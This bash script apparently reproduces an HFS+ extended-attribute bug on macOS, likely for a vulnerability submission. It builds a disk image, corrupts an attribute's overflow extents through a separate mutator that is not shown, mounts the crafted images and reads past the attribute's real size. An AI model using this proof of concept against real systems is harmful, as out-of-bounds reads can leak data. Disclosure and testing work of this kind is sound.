#!/usr/bin/env bash
set -euo pipefail

script_dir="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
submissions_dir="$(cd "$script_dir/.." && pwd)"
xprobe="${HFS_XATTR_PROBE:-$submissions_dir/build/hfs_xattr_probe}"
mutator="${HFS_XATTR_MUTATOR:-$script_dir/hfs_xattr_extent_mutator.py}"

work_dir="${1:-$script_dir/work_overflow_read}"
base_img="$work_dir/base.img"
bad_img="$work_dir/malformed_overflow.img"
alias_img="$work_dir/total_blocks_consistent_overlap.img"
mnt="$work_dir/mnt"

if [ ! -x "$xprobe" ]; then
	echo "missing $xprobe; run: make -C $submissions_dir hfs" >&2
	exit 2
fi

mkdir -p "$work_dir" "$mnt"

attached_devices=()
detach_all() {
	if [ "${#attached_devices[@]}" -eq 0 ]; then
		return
	fi
	for dev in "${attached_devices[@]}"; do
		hdiutil detach "$dev" -force >/dev/null 2>&1 || true
	done
}
trap detach_all EXIT INT TERM

if [ ! -f "$base_img" ]; then
	mkfile 128m "$base_img"
	dev="$(hdiutil attach -nomount "$base_img" | awk '$1 ~ "^/dev/" {print $1; exit}')"
	attached_devices+=("$dev")
	newfs_hfs -v XATTR_EXTENT "$dev" >/dev/null
	hdiutil detach "$dev" -force >/dev/null
	attached_devices=()
fi

dev="$(hdiutil attach -nobrowse -mountpoint "$mnt" "$base_img" | awk '$1 ~ "^/dev/" {print $1; exit}')"
attached_devices+=("$dev")

touch "$mnt/victim"
"$xprobe" set "$mnt/victim" user.rumpus65536 65536 0x41
"$xprobe" set "$mnt/victim" user.rumpus131072 131072 0x42
sync
hdiutil detach "$dev" -force >/dev/null
attached_devices=()

python3 "$mutator" "$base_img" \
	--name user.rumpus65536 \
	--overflow-out "$bad_img" \
	--malformed-overflow \
	--grow-logical

python3 "$mutator" "$base_img" \
	--name user.rumpus65536 \
	--overflow-out "$alias_img" \
	--overlap-blocks 1 \
	--grow-logical

read_successes=0
read_failures=0
run_read_case() {
	local label="$1"
	local img="$2"
	local rc

	echo "== $label =="
	rm -rf "$mnt"
	mkdir -p "$mnt"
	dev="$(hdiutil attach -readonly -nobrowse -mountpoint "$mnt" "$img" | awk '$1 ~ "^/dev/" {print $1; exit}')"
	attached_devices+=("$dev")
	set +e
	"$xprobe" get "$mnt/victim" user.rumpus65536 69632
	rc=$?
	set -e
	hdiutil detach "$dev" -force >/dev/null
	attached_devices=()
	rm -rf "$mnt"
	mkdir -p "$mnt"
	if [ "$rc" -eq 0 ]; then
		read_successes=$((read_successes + 1))
		echo "read_status label=\"$label\" rc=0"
	else
		read_failures=$((read_failures + 1))
		echo "read_status label=\"$label\" rc=$rc continuing=1"
	fi
}

run_read_case "malformed overflow read" "$bad_img"
run_read_case "total-blocks-consistent overlap read" "$alias_img"

echo "base=$base_img"
echo "malformed=$bad_img"
echo "overlap=$alias_img"
echo "read_summary successes=$read_successes failures=$read_failures"

if [ "$read_successes" -eq 0 ]; then
	exit 1
fi
